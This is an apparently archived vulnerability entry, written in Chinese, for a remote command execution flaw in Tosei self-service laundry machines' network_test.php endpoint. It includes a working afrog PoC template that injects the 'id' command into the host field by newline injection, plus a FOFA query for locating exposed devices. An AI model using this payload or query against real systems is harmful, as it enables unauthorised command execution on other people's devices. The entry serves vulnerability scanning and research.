---
title: 'tosei-network-test-rce: Tosei自助洗衣机network_test.php接口存在远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: tosei-network-test-rce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tosei-network-test-rce.yaml
biupoc_url: https://poc.biu.life/ti/4NuzR2p0ip5BxZCaIjzpsfiAP7O486gWNFyHLOoQtzX8GAkaRDMFD-CxbkD_NwKD-mfzgcorJ7E48rzKbSmggW2lRS0U-Jpifdej2_ixt_AQ4NV1m8jN-N7gbhKp1fHIAFqOWIKA545MaAqv0wq682iE_-c
references:
- https://cn-sec.com/archives/2225959.html
- https://blog.csdn.net/fushuang333/article/details/135328616
- https://developer.baidu.com/article/details/2831636
- https://cn-sec.com/archives/2323148.html
- https://www.ddpoc.com/DVB-2023-5537.html
- https://cn-sec.com/archives/2381107.html
---

# tosei-network-test-rce: Tosei自助洗衣机network_test.php接口存在远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4NuzR2p0ip5BxZCaIjzpsfiAP7O486gWNFyHLOoQtzX8GAkaRDMFD-CxbkD_NwKD-mfzgcorJ7E48rzKbSmggW2lRS0U-Jpifdej2_ixt_AQ4NV1m8jN-N7gbhKp1fHIAFqOWIKA545MaAqv0wq682iE_-c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tosei-network-test-rce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tosei自助洗衣机network_test.php接口存在远程命令执行漏洞fofa语法：body="tosei_login_check.php"

## PoC

```yaml
id: tosei-network-test-rce

info:
  name: Tosei自助洗衣机network_test.php接口存在远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    Tosei自助洗衣机network_test.php接口存在远程命令执行漏洞
    fofa语法：body="tosei_login_check.php"
  reference:
    - https://mp.weixin.qq.com/s/Db9VL401Q5vLZCcw1fiZPw
  tags: Tosei,rce
  created: 2025/09/09

rules:
  r0:
    request:
      method: POST
      path: /cgi-bin/login.php/cgi-bin/network_test.php
      body: |
        host=%0aid%0a&command=ping
    expression: response.status == 200 &&  "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_tosei-network-test-rce-tosei自助洗衣机network-test-php接口存在远程命令执行漏洞.yaml`](../../pocs/2025/2025_tosei-network-test-rce-tosei自助洗衣机network-test-php接口存在远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tosei-network-test-rce.yaml
- https://cn-sec.com/archives/2225959.html
- https://blog.csdn.net/fushuang333/article/details/135328616
- https://developer.baidu.com/article/details/2831636
- https://cn-sec.com/archives/2323148.html
- https://www.ddpoc.com/DVB-2023-5537.html
- https://cn-sec.com/archives/2381107.html
